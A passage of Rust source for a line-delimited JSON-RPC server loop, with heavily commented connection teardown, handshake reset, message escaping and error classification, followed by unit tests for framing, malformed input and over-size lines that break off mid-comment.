/// the ONE path to `Server` for the risky section instead of a second, competing one: every
/// existing `server.foo()` call site keeps compiling unchanged (auto-deref resolves through the
/// wrapper), and the wrapper's `Drop` impl is the only thing that ever needs `&mut Server`
/// again, at the moment it already legitimately has it.
struct TeardownOnDrop<'s> {
    server: &'s mut Server,
    connection: ConnectionId,
}

impl std::ops::Deref for TeardownOnDrop<'_> {
    type Target = Server;
    fn deref(&self) -> &Server {
        self.server
    }
}

impl std::ops::DerefMut for TeardownOnDrop<'_> {
    fn deref_mut(&mut self) -> &mut Server {
        self.server
    }
}

impl Drop for TeardownOnDrop<'_> {
    fn drop(&mut self) {
        self.server.detach_control_writer();
        self.server.handle_inbound(Inbound::Disconnected {
            connection: self.connection,
        });
    }
}

/// **Termination contract:** the connection ends when the client closes its write end (EOF). A
/// client that neither reads nor closes can leave `serve` blocked in the read — exactly as true
/// of the old single loop blocked in `read_until`, so not a regression, but now a stated
/// contract rather than an accident. Both in-repo clients close their pipe ends on exit, and
/// stdio serving ends at process death.
///
/// **Re-expressed on the three primitives (plan Task 4), same signature.** `serve` is
/// `spawn_connection` plus `dispatch_loop`, called for exactly one connection tagged
/// `ConnectionId::LOCAL` — the same identity `Server::handle`/`handle_emit` use, and the reason
/// a subscription started on one `serve` call is still there on the next one over the same bare
/// `Server` (this module's own doc explains why `LOCAL` is a permanent registry member).
/// **The handshake does NOT carry over the same way (Fix 6, round 3B adversarial review
/// 2026-08-28):** every call resets it at its own entry (`server.reset_local_handshake()`,
/// first line of the body below), because — unlike a subscription — each `serve` call is a NEW
/// logical connection, and the protocol requires a fresh `initialize` on every one. Before this
/// fix, `handshaken(LOCAL)` stayed `true` forever after the first `serve` call's `initialize`,
/// so every later call's own `initialize` fell into `handle_emit`'s "already completed"
/// refusal instead — see `Connections::reset_local_handshake`'s own doc for the full account.
/// `ConnectionId` never reaches the wire (spec §1.2) either way, so nothing about which id
/// `serve` tags its own connection with — or when that connection's handshake resets — is
/// client-observable; a reconnecting client cannot tell THIS call apart from a genuinely new
/// one, so it must not behave differently from one.
///
/// **concurrent-turns-plan.md Task 4: this function threads every turn it dispatches.**
/// `server.enable_turn_threads()` (first line of the body below, right after the handshake
/// reset) makes every `turn/submit` run on its own turn-runner thread
/// (`Server::dispatch_submit_turn`'s threaded branch) — concurrent-turns.md §10's "`serve`-
/// driven servers always use turn threads" line, implemented. Task 3c tried the identical call
/// here first and the coordinator's own gate reverted it the same day (measured 2026-09-19
/// 23:29, tree hung 9h: `cargo nextest run -p hephaestus-server -p hephaestus-gateway
/// -p hephaestus-tui` put ≥12 tests FAILED and 4 never finished, every one of them a test that
/// steers, interrupts, disconnects, or answers an approval mid-turn) — because `ControlInbox`
/// had not yet split into a router and a per-turn `TurnControls` (concurrent-turns.md §4.1) for
/// a threaded turn to be reached through. This task is that split: `route`'s
/// `Request::Steer`/`Request::Interrupt`/`Request::ApprovalResponse` arms route to a real
/// per-turn channel, `Server::spawn_turn_thread` wires `agent.set_controls` and a real
/// interactive approver, and `StoreOp::MintApproval` mints and broadcasts for real. `serve_stdio`
/// inherits this function's own behavior, being `serve` over stdio.
pub fn serve<R: BufRead + Send, W: Write + Send>(
    server: &mut Server,
    input: R,
    output: W,
) -> Result<(), ServeError> {
    // Fix 6 (round 3B adversarial review 2026-08-28): a fresh `serve` call is a NEW connection
    // under THIS function's own control, not the wire's — reset LOCAL's handshake before
    // `spawn_connection` below can hand `dispatch_loop` this call's own `initialize` request.
    // Safe here in a way `disconnect` clearing it would not be (not reachable via a forged
    // `Inbound::Disconnected` — see `Connections::reset_local_handshake`'s own doc) and
    // necessary (without it, `handshaken(LOCAL)` is still `true` from a PRIOR `serve` call, and
    // this call's own `initialize` is refused instead of completing).
    server.reset_local_handshake();

    // concurrent-turns-plan.md Task 4's own first line (re-added at the exact site Task 3c's
    // own doc — now this comment — left for it): `server.enable_turn_threads()` HERE makes
    // every `turn/submit` this call dispatches run on its own turn-runner thread
    // (`Server::dispatch_submit_turn`'s threaded branch, `Server.turn_threads`'s doc) —
    // concurrent-turns.md §10's "`serve`-driven servers always use turn threads" ruling, now
    // implemented rather than merely stated. Task 3c tried this same call and the coordinator's
    // gate reverted it the same day (measured 2026-09-19 23:29: ≥12 FAILED + 4 HUNG across
    // `crates/server/tests/subagents_controls_e2e.rs` and `crates/tui/tests/end_to_end.rs`,
    // every one a test that steers, interrupts, disconnects, or answers an approval mid-turn
    // against a control surface nothing had wired yet). This task is what wires it: `route`'s
    // `Request::Steer`/`Request::Interrupt`/`Request::ApprovalResponse` arms route to a real
    // per-turn `crate::controls::RoutedControl` channel now, `crate::controls::ThreadedControls`/
    // `ThreadedApprover` back `agent.set_controls`/the substituted approver
    // (`Server::spawn_turn_thread`), and `StoreOp::MintApproval` mints and broadcasts for real
    // (`Server::handle_store_op`) — the gaps the coordinator's measurement named are closed, not
    // merely made loud.
    server.enable_turn_threads();

    // One connection, so `pending` only ever holds 0 or 1 — see `spawn_connection`'s and
    // `dispatch_loop`'s own docs for why it still has to exist even in the N=1 case: it is what
    // lets `dispatch_loop` tell "about to receive the `Connected` this call just sent" apart
    // from "genuinely nothing outstanding" without a non-blocking channel peek. Declared OUTSIDE
    // the scope below, not inside the closure: `spawn_connection`'s `pending: &'s AtomicUsize`
    // is bound to the scope's own `'s`, which outlives the closure body (the scope only returns
    // once every spawned thread has joined) — a binding local to the closure does not.
    let pending = AtomicUsize::new(0);
    std::thread::scope(|scope| {
        let inbound_tx = server.inbound_sender();
        let spawned = spawn_connection(
            scope,
            ConnectionId::LOCAL,
            inbound_tx,
            &pending,
            input,
            output,
            None,
        );
        server.attach_control_writer(spawned.writer.clone());

        // From here on, every `server.foo(..)` call below goes through the guard, not the raw
        // `&mut Server` — see `TeardownOnDrop`'s own doc for why this has to be a
        // `Deref`/`DerefMut` wrapper rather than a closure. Wrapped only now, not from the top
        // of this function, because `inbound_sender`/`attach_control_writer` just above are
        // what establish the very things this guard exists to tear down; nothing before this
        // point can panic in a way the guard would need to catch.
        let mut server = TeardownOnDrop {
            server,
            connection: ConnectionId::LOCAL,
        };

        let dispatch_result = dispatch_loop(&mut server, &pending);

        // Explicit `drop(server)` (not a bare method call) is what makes the SAME teardown run
        // during a panic's unwind, at the point the panic actually passes through this frame —
        // a bare method call can never do that. On the ordinary path this costs nothing new:
        // `dispatch_loop` already reached a `Disconnected` for this connection before
        // returning, so both calls inside `TeardownOnDrop::drop` are no-ops here; what changed
        // is that the SAME two calls now also run when `dispatch_loop` panics instead of
        // returning.
        drop(server);

        let connection_result = spawned.join();

        // A dispatch-side error takes precedence, then the connection's own (reader error
        // first, then writer's) — `BrokenPipe` keeps `ServeError::Io`'s documented
        // map-to-clean-exit guidance at the caller.
        dispatch_result?;
        connection_result
    })
}

/// Serves one client over the process's own stdin/stdout.
pub fn serve_stdio(server: &mut Server) -> Result<(), ServeError> {
    // The OWNED handles, not `lock()`: `StdinLock`/`StdoutLock` hold thread-local guards and
    // are not `Send`, and `serve`'s writer half now moves to the writer thread (spec §6.4.3).
    // `Stdin`/`Stdout` lock per call instead — this is a single-client NDJSON stream, so the
    // per-call locking costs nothing that matters here.
    serve(
        server,
        std::io::BufReader::new(std::io::stdin()),
        std::io::stdout(),
    )
}

/// Writes one message as a single NDJSON line, then flushes.
///
/// Escapes U+2028 and U+2029 as ` `/` ` even though `serde_json` emits them as raw
/// UTF-8: a JavaScript client using `readline` splits lines on those two code points (both are
/// valid line terminators in the ECMAScript grammar) and would see a truncated frame — the
/// failure `pi` documents for its RPC mode (spec §10 Q6). The escape is still legal JSON (a
/// `\uXXXX` string escape), so a Rust client reading it back gets the identical code point
/// either way; only the wire bytes differ from vanilla `serde_json` output.
pub fn write_message<W: Write>(w: &mut W, msg: &ServerMessage) -> std::io::Result<()> {
    let json = serde_json::to_string(msg)
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))?;
    let mut escaped = String::with_capacity(json.len());
    for ch in json.chars() {
        match ch {
            '\u{2028}' => escaped.push_str("\\u2028"),
            '\u{2029}' => escaped.push_str("\\u2029"),
            other => escaped.push(other),
        }
    }
    w.write_all(escaped.as_bytes())?;
    w.write_all(b"\n")?;
    w.flush()
}

/// Parses one NDJSON line. A malformed line NEVER kills the session; it becomes an error
/// response. Recovers `id` when possible so the client can correlate.
///
/// Classification is STRUCTURAL — never matches on serde's `Display` text (spec §6.3, amended
/// per the Task 1 ruling below):
///   not valid UTF-8 (checked in [`serve`], before a `&str` even exists), or not
///     valid JSON                                      => `-32700`
///   valid JSON with no `method` string, INCLUDING a
///     JSON array (a batch, rejected per spec §5.1)     => `-32600`
///   `jsonrpc` absent or not `"2.0"`                     => `-32600`
///   `method` present, `!Request::is_known_method`      => `-32601`
///   `method` known, full decode fails                  => `-32602`
/// Implemented by decoding to `serde_json::Value` first and reading `.get("method")`/
/// `.get("jsonrpc")`. Without the `method` split `-32602` is unreachable: every bad-params
/// case on a known method used to be misfiled as `-32600`/`-32601` by matching on serde's
/// error text.
///
/// **The `jsonrpc` ruling (spec §5.6 vs §6.3, amended):** §6.3's structural table used to route
/// a bad envelope version straight to the known-method check, so `{"jsonrpc":"1.0", "id":1,
/// "method":"session/create", "params":{...}}` fell through to the full decode and failed on
/// `JsonRpcVersion` — answering `-32602` even though the params were fine and the *envelope
/// version* was wrong. `jsonrpc` is now probed structurally BEFORE the known-method check: the
/// version field is the outermost contract, and a line that fails it is not speaking this
/// protocol at all, so classifying it by the quality of its `params` was incoherent. The
/// no-`method` check stays first regardless — a batch (a JSON array) has no `jsonrpc` field
/// either, so both orderings land on `-32600` for a batch; this is purely about which text the
/// client reads.
pub fn read_message(line: &str) -> Result<ClientMessage, RpcError> {
    parse_line(line).2
}

/// The shared implementation behind [`read_message`]: also recovers the `id`, which
/// `read_message`'s signature (fixed by the protocol design) has no room to return but [`serve`]
/// needs to attach to the error frame it writes, and the raw `method` string, which
/// [`spawn_connection`]'s `--method-log` observer needs regardless of whether the line goes on
/// to decode cleanly (web-client-plan.md Task 2/W4a). `method` is `Some` from the point this
/// function can read a `method` key as a JSON string onward — i.e. for every return below
/// EXCEPT the two earliest failures (unparseable JSON; no `method` key at all), which never had
/// a method string to report in the first place.
fn parse_line(
    line: &str,
) -> (
    Option<RequestId>,
    Option<String>,
    Result<ClientMessage, RpcError>,
) {
    let value: serde_json::Value = match serde_json::from_str(line) {
        Ok(v) => v,
        Err(e) => return (None, None, Err(RpcError::parse_error(e.to_string()))),
    };

    let id = value
        .get("id")
        .cloned()
        .and_then(|v| serde_json::from_value::<RequestId>(v).ok());

    // `Value::get("method")` returns `None` uniformly for an object with no `method` key AND
    // for a top-level JSON array (a batch) — arrays only index by position, never by a string
    // key — so both land in the same `-32600` arm without a separate array check.
    let method = match value.get("method").and_then(|m| m.as_str()) {
        Some(method) => method,
        None => {
            return (
                id,
                None,
                Err(RpcError::invalid_request(
                    "envelope carries no `method` string: either a malformed shape or a JSON \
                     array (this protocol version accepts no batches, spec §5.1)",
                )),
            );
        }
    };
    let method = method.to_string();

    // The Task 1 ruling: probe `jsonrpc` structurally, BEFORE the known-method check below. A
    // missing or non-`"2.0"` version is `-32600` — the version field is the outermost
    // contract, and a line that fails it is not speaking this protocol at all, so it must not
    // be classified by the quality of its `params` (which is what letting it fall through to
    // the known-method check, then the full decode, used to do).
    let jsonrpc_is_2_0 = matches!(value.get("jsonrpc").and_then(|v| v.as_str()), Some("2.0"));
    if !jsonrpc_is_2_0 {
        return (
            id,
            Some(method),
            Err(RpcError::invalid_request("envelope is not JSON-RPC 2.0")),
        );
    }

    if !Request::is_known_method(&method) {
        return (
            id,
            Some(method.clone()),
            Err(RpcError::method_not_found(&method)),
        );
    }

    match serde_json::from_value::<ClientMessage>(value) {
        Ok(msg) => (id, Some(method), Ok(msg)),
        Err(e) => (
            id,
            Some(method),
            Err(RpcError::invalid_params(e.to_string())),
        ),
    }
}

#[cfg(test)]
mod tests {
    use std::io::Cursor;
    use std::path::Path;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::sync::{Arc, Condvar, Mutex};

    use hephaestus_events::{
        ContentBlock, Event, EventBody, Seq, SessionId, StepId, SurfaceEvent, Timestamp,
        UserMessage, UserOrigin,
    };
    use hephaestus_protocol::{
        Capabilities, Capability, HiddenFilter, JsonRpcNotification, JsonRpcResponse,
        JsonRpcVersion, Notification, Outcome, PROTOCOL_VERSION, Request, Response,
    };

    use super::*;
    use crate::store::{FixedClock, SessionStore};

    fn test_server() -> Server {
        Server::new(
            SessionStore::open(Path::new(":memory:"), Box::new(FixedClock::new(1_000))).unwrap(),
        )
    }

    fn line(id: u64, request: Request) -> String {
        let msg = ClientMessage {
            jsonrpc: JsonRpcVersion,
            id: Some(RequestId::Number(id)),
            request,
        };
        format!("{}\n", serde_json::to_string(&msg).unwrap())
    }

    fn initialize_line(id: u64) -> String {
        line(
            id,
            Request::Initialize {
                protocol_version: PROTOCOL_VERSION,
                client: "test-client".to_string(),
            },
        )
    }

    fn create_session_line(id: u64) -> String {
        line(
            id,
            Request::CreateSession {
                cwd: "/repo".to_string(),
                model: "claude".to_string(),
                parent: None,
                forked_from: None,
            },
        )
    }

    /// Parses `output` (raw NDJSON bytes) into one `ServerMessage` per non-empty line, failing
    /// loudly if any line is not valid JSON or leaves trailing bytes unparsed — the same
    /// implicit contract `one_message_per_line` pins explicitly.
    fn parse_output(output: &[u8]) -> Vec<ServerMessage> {
        let text = String::from_utf8(output.to_vec()).expect("output must be valid UTF-8");
        text.lines()
            .filter(|l| !l.is_empty())
            .map(|l| serde_json::from_str(l).unwrap_or_else(|e| panic!("bad line {l:?}: {e}")))
            .collect()
    }

    fn response_of(msg: &ServerMessage) -> &JsonRpcResponse {
        match msg {
            ServerMessage::Response(r) => r,
            ServerMessage::Notification(n) => panic!("expected a response, got {n:?}"),
        }
    }

    /// Task 9 (spec §6.4.6): a server served over the REAL `serve` loop — the production
    /// shape `cli::server_for` builds for every subcommand — advertises `v1_with_controls` at
    /// the handshake: `Steering` and `Approvals` served. `Compaction` is served too as of
    /// compaction-plan.md Task 9 (compaction.md §6.3) — no longer the exception it once was.
    /// Since server-collapse-plan.md Task 2, this is no longer one half of a bare-vs-controls
    /// pairing: `test_server()` elsewhere in this module advertises the identical split now,
    /// because every construction is controls-bearing.
    #[test]
    fn serve_with_controls_advertises_steering_and_approvals() {
        let mut server = Server::with_ingredients(
            SessionStore::open(Path::new(":memory:"), Box::new(FixedClock::new(1_000))).unwrap(),
            Box::new(crate::dispatch::EchoIngredients),
            Box::new(hephaestus_core::FixedClock::new(0)),
        );
        let mut output = Vec::new();
        serve(
            &mut server,
            Cursor::new(initialize_line(1).into_bytes()),
            &mut output,
        )
        .unwrap();

        let messages = parse_output(&output);
        match &response_of(&messages[0]).outcome {
            Outcome::Result(Response::Initialized { capabilities, .. }) => {
                assert_eq!(
                    capabilities,
                    &hephaestus_protocol::Capabilities::v1_with_controls()
                );
                assert!(capabilities.serves(hephaestus_protocol::Capability::Steering));
                assert!(capabilities.serves(hephaestus_protocol::Capability::Approvals));
                assert!(capabilities.serves(hephaestus_protocol::Capability::Compaction));
            }
            other => panic!("expected Initialized, got {other:?}"),
        }
    }

    /// **Fix 6 pin (round 3B adversarial review 2026-08-28): a SECOND `serve` call over the
    /// SAME `Server` can complete its own `initialize`, exactly like the first.** Before the
    /// fix, `handshaken(LOCAL)` never reset between calls (`disconnect` deliberately never
    /// clears it — see `Connections::disconnect`'s own doc), so this test's second call hit
    /// `handle_emit`'s "already completed on this connection" refusal instead of
    /// `Response::Initialized`. This is the ONLY place in this module that pins the
    /// cross-`serve`-call boundary itself; every other multi-`serve`-call test below pins a
    /// DIFFERENT property and now sends its own fresh `initialize` per call, per Fix 6's own
    /// contract (a `serve` call is a new logical connection, not a continuation).
    #[test]
    fn a_second_serve_call_can_reinitialize_after_the_first_disconnects() {
        let mut server = test_server();

        // First `serve` call: a client connects, initializes, and disconnects (Cursor EOF).
        let mut output1 = Vec::new();
        serve(
            &mut server,
            Cursor::new(initialize_line(1).into_bytes()),
            &mut output1,
        )
        .unwrap();
        match &response_of(&parse_output(&output1)[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("first serve call: expected Initialized, got {other:?}"),
        }

        // Second `serve` call, same `Server`: a NEW logical connection (a browser refresh, a
        // restarted client) — must be able to `initialize` again, not hit "already completed".
        let mut output2 = Vec::new();
        serve(
            &mut server,
            Cursor::new(initialize_line(1).into_bytes()),
            &mut output2,
        )
        .unwrap();
        match &response_of(&parse_output(&output2)[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!(
                "second serve call: expected Initialized, got {other:?} — LOCAL's handshake \
                 from the FIRST serve call must not survive into this one"
            ),
        }
    }

    /// Test 1 (brief): the §8.1 flow over in-memory pipes — `Initialized`, `SessionCreated`,
    /// `Appended`, in that order, with nothing else interleaved (no subscriber, so no pushed
    /// notifications).
    #[test]
    fn round_trips_a_session_over_pipes() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(&initialize_line(1));
        input.push_str(&create_session_line(2));

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 2);
        match &response_of(&messages[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
        let session = match &response_of(&messages[1]).outcome {
            Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
            other => panic!("expected SessionCreated, got {other:?}"),
        };

        // Now append against the freshly created session, over a second `serve` call against
        // the same `Server`. Fix 6 (round 3B adversarial review 2026-08-28): a second `serve`
        // call is a NEW logical connection, not a continuation — `session/store` state persists
        // (the session really is still there), but the HANDSHAKE does not, so this round needs
        // its own fresh `initialize` before the append, exactly as any other new connection
        // would. `session/create` already appended the session's one real `Preamble` (Task 10),
        // so this append is a `StepStarted` instead — any other legal event proves the same
        // round-trip property without colliding on `AppendError::PreambleAlreadyPresent`.
        let mut input2 = initialize_line(1);
        input2.push_str(&line(
            2,
            Request::Append {
                session,
                events: vec![hephaestus_protocol::EventDraft {
                    at: Timestamp(1),
                    body: EventBody::Journal(hephaestus_events::JournalEvent::StepStarted {
                        step: StepId::new(0, 0),
                    }),
                }],
            },
        ));
        let mut output2 = Vec::new();
        serve(&mut server, Cursor::new(input2.into_bytes()), &mut output2).unwrap();
        let more = parse_output(&output2);
        assert_eq!(more.len(), 2);
        match &response_of(&more[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
        match &response_of(&more[1]).outcome {
            Outcome::Result(Response::Appended { .. }) => {}
            other => panic!("expected Appended, got {other:?}"),
        }
    }

    /// Test 2 (brief): every message occupies exactly one line — splitting on `\n` yields
    /// exactly as many non-empty lines as messages produced, even when a message's own string
    /// content contains an embedded `\n` (which JSON escapes as the two-byte sequence `\n`, not
    /// a raw newline byte).
    #[test]
    fn one_message_per_line() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(&initialize_line(1));
        input.push_str(&create_session_line(2));

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();
        let session = match &response_of(&parse_output(&output)[1]).outcome {
            Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
            other => panic!("expected SessionCreated, got {other:?}"),
        };

        // Subscribe, then append a user message whose text embeds a raw newline — this is
        // where a naive "just split on \n" writer would break the framing. A second `serve`
        // call, so (Fix 6, round 3B adversarial review 2026-08-28) a fresh `initialize` opens
        // this round too — a `serve` call is a new logical connection, not a continuation.
        let mut input2 = initialize_line(1);
        input2.push_str(&line(
            2,
            Request::Subscribe {
                session: session.clone(),
                from_seq: Seq(0),
            },
        ));
        input2.push_str(&line(
            3,
            Request::Append {
                session,
                events: vec![hephaestus_protocol::EventDraft {
                    at: Timestamp(1),
                    body: EventBody::Surface(SurfaceEvent::Preamble(hephaestus_events::Preamble {
                        system_prompt: hephaestus_events::SystemPrompt(
                            "line one\nline two".to_string(),
                        ),
                        tools: vec![],
                    })),
                }],
            },
        ));

        let mut output2 = Vec::new();
        serve(&mut server, Cursor::new(input2.into_bytes()), &mut output2).unwrap();

        let text = String::from_utf8(output2.clone()).unwrap();
        let non_empty_lines: Vec<&str> = text.lines().filter(|l| !l.is_empty()).collect();
        let messages = parse_output(&output2);
        // 1 `Initialized` response (this round's own fresh handshake) + 1 `Subscribed`
        // response + 1 historical replay of `session_started` (seq 0, nothing else exists yet)
        // + 1 pushed `stream/event` (the preamble carrying the embedded `\n`) + 1 `Appended`
        // response.
        assert_eq!(non_empty_lines.len(), messages.len());
        assert_eq!(messages.len(), 5, "unexpected message count: {messages:?}");
    }

    /// Test 3 (brief): a malformed line never kills the loop. `{garbage}` is not valid JSON at
    /// all (`-32700`); a syntactically valid JSON object missing the envelope fields answers
    /// `-32600`; the valid request that follows is still answered normally.
    #[test]
    fn malformed_line_is_not_fatal() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str("{garbage}\n");
        input.push_str("{\"foo\":\"bar\"}\n");
        input.push_str(&initialize_line(1));

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 3);
        match &response_of(&messages[0]).outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::PARSE_ERROR),
            other => panic!("expected a parse error, got {other:?}"),
        }
        match &response_of(&messages[1]).outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::INVALID_REQUEST),
            other => panic!("expected an invalid-request error, got {other:?}"),
        }
        match &response_of(&messages[2]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
    }

    /// Test 3b (brief): a line whose `id` is readable but whose `method` is unknown answers
    /// `-32601` carrying that `id`; a line that is not JSON at all cannot recover an `id` and
    /// answers `id: null`.
    #[test]
    fn parse_error_recovers_the_id_when_possible() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(
            "{\"jsonrpc\":\"2.0\",\"id\":42,\"method\":\"totally/unknown\",\"params\":{}}\n",
        );
        input.push_str("not json at all\n");

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 2);
        let first = response_of(&messages[0]);
        assert_eq!(first.id, Some(RequestId::Number(42)));
        match &first.outcome {
            Outcome::Error(e) => {
                assert_eq!(e.code, hephaestus_protocol::codes::METHOD_NOT_FOUND)
            }
            other => panic!("expected MethodNotFound, got {other:?}"),
        }

        let second = response_of(&messages[1]);
        assert_eq!(second.id, None);
        match &second.outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::PARSE_ERROR),
            other => panic!("expected a parse error, got {other:?}"),
        }
    }

    /// Task 14, test 1: a line over `MAX_FRAME_BYTES` is refused `-32700`, carrying a typed
    /// `BadFrame` detail that names BOTH the cap and the line's actual size — not just the
    /// generic "line was not valid JSON" text `RpcError::parse_error` would give it.
    #[test]
    fn a_line_over_the_cap_is_refused_with_parse_error_naming_the_limit() {
        let mut server = test_server();
        let mut input = "x".repeat(MAX_FRAME_BYTES + 1);
        input.push('\n');
        let actual_line_len = input.len(); // includes the trailing `\n` `read_line_capped` counts

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 1, "{messages:?}");
        let response = response_of(&messages[0]);
        assert_eq!(response.id, None, "an over-cap line cannot recover an id");
        match &response.outcome {
            Outcome::Error(e) => {
                assert_eq!(e.code, hephaestus_protocol::codes::PARSE_ERROR);
                match &e.data {
                    Some(hephaestus_protocol::ErrorData::BadFrame { detail }) => {
                        assert!(
                            detail.contains(&MAX_FRAME_BYTES.to_string()),
                            "detail must name the limit: {detail}"
                        );
                        assert!(
                            detail.contains(&actual_line_len.to_string()),
                            "detail must name the actual size: {detail}"
                        );
                    }
                    other => panic!("expected a BadFrame detail, got {other:?}"),
                }
            }
            other => panic!("expected a parse error, got {other:?}"),
        }
    }

    /// Task 14, test 2: the reader resynchronises at the `\n` terminating an over-cap line —
    /// the valid request right behind it is still answered normally, exactly as
    /// `malformed_line_is_not_fatal` already proves for the three pre-existing envelope errors.
    #[test]
    fn the_reader_resynchronises_at_the_next_newline_after_an_over_cap_line() {
        let mut server = test_server();
        let mut input = "x".repeat(MAX_FRAME_BYTES + 1);
        input.push('\n');
        input.push_str(&initialize_line(1));

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 2, "{messages:?}");
        match &response_of(&messages[0]).outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::PARSE_ERROR),
            other => panic!("expected a parse error for the over-cap line, got {other:?}"),
        }
        match &response_of(&messages[1]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
    }

    /// A `Read` that manufactures `remaining` bytes of `fill` on demand, then one `\n`, then
    /// EOF — so Task 14's test 3 can drive `read_line_capped` with a line far larger than any
    /// cap without ever allocating the whole thing up front (that allocation is exactly what
    /// this test exists to prove `read_line_capped` never performs).
    struct Repeat {
        remaining: usize,
        newline_sent: bool,
        fill: u8,
    }

    impl std::io::Read for Repeat {
        fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
            if buf.is_empty() {
                return Ok(0);
            }
            if self.remaining == 0 {
                if self.newline_sent {
                    return Ok(0);
                }
                self.newline_sent = true;
                buf[0] = b'\n';
                return Ok(1);
            }
            let n = buf.len().min(self.remaining);
            buf[..n].fill(self.fill);
            self.remaining -= n;
            Ok(n)
        }
    }

    /// Task 14, test 3: the over-cap line is refused WITHOUT being fully buffered. `HUGE` is
    /// generated on the fly by [`Repeat`] rather than allocated up front, and `CAP` is far
    /// smaller than any one `BufReader` chunk, so if `read_line_capped` ever copied an over-cap
    /// chunk into `buf` regardless, `buf.len()` would jump straight past `CAP` by a whole
    /// chunk's width — this asserts it never does, while still proving every one of `HUGE`'s
    /// bytes was read and counted (the resynchronisation Task 14's test 2 relies on, at the
    /// unit level).
    #[test]
    fn the_over_cap_line_is_not_fully_buffered() {
        const HUGE: usize = 32 * 1024 * 1024;
        const CAP: usize = 16;
        let mut input = std::io::BufReader::new(Repeat {
            remaining: HUGE,
            newline_sent: false,
            fill: b'x',
        });
        let mut buf: Vec<u8> = Vec::new();
        let (total, over_cap) =
            read_line_capped(&mut input, &mut buf, CAP).expect("a Repeat reader never errors");

        assert!(
            over_cap,
            "a {HUGE}-byte line must be reported over a {CAP}-byte cap"
        );
        assert_eq!(
            total,
            HUGE + 1,
            "every byte of the over-cap line (plus its newline) must still be counted"
        );
        assert!(
            buf.len() <= CAP,
            "the over-cap line must not be buffered past the cap: buf.len() = {}",
            buf.len()
        );
    }

    /// Amendment 71cfefe / spec §6.3: expectation DELIBERATELY changed from `-32600` to
    /// `-32602`. `Request` carries nested enums (`SessionEndReason`, `EventBody`,
    /// `ApprovalDecision`, ...), so a bad *nested* value fails to decode — but the method name
    /// itself (`session/close`) is perfectly valid, and structural classification (spec §6.3)
    /// runs `Request::is_known_method` on the method BEFORE ever attempting the full decode:
    /// a known method whose decode then fails is `-32602 InvalidParams` by definition, not
    /// `-32600`. The prior implementation matched on serde's `Display` text (`"unknown variant
    /// ..."`) to catch exactly this case as `-32600`; that string-matching is gone, and with it
    /// the special-cased answer — this is the SAME bad-nested-enum input as before, now
    /// answering the code the structural rule actually produces.
    #[test]
    fn bad_nested_enum_value_is_invalid_params_not_method_not_found() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(
            "{\"jsonrpc\":\"2.0\",\"id\":7,\"method\":\"session/close\",\
             \"params\":{\"session\":\"s1\",\"reason\":\"bogus_reason\"}}\n",
        );

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 1);
        let resp = response_of(&messages[0]);
        assert_eq!(resp.id, Some(RequestId::Number(7)));
        match &resp.outcome {
            Outcome::Error(e) => assert_eq!(
                e.code,
                hephaestus_protocol::codes::INVALID_PARAMS,
                "a known method whose nested params fail to decode is InvalidParams, not \
                 MethodNotFound and not (as before this amendment) InvalidRequest"
            ),
            other => panic!("expected an invalid-params error, got {other:?}"),
        }
    }

    /// FIX 1: the genuinely-unknown-method case must still answer `-32601` (guards against an
    /// overcorrection that makes every unknown-variant error `-32600`).
    #[test]
    fn genuinely_unknown_method_is_still_method_not_found() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(
            "{\"jsonrpc\":\"2.0\",\"id\":9,\"method\":\"totally/unknown\",\"params\":{}}\n",
        );

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 1);
        let resp = response_of(&messages[0]);
        assert_eq!(resp.id, Some(RequestId::Number(9)));
        match &resp.outcome {
            Outcome::Error(e) => {
                assert_eq!(e.code, hephaestus_protocol::codes::METHOD_NOT_FOUND)
            }
            other => panic!("expected MethodNotFound, got {other:?}"),
        }
    }

    /// gateway-crate.md §9.3 / plan Task 2 test 2: `log/export` left the protocol in this
    /// version (`PROTOCOL_VERSION` 2 → 3) — it is not merely unserved, it does not exist. A
    /// raw line naming it must classify exactly like `totally/unknown` above: `-32601`
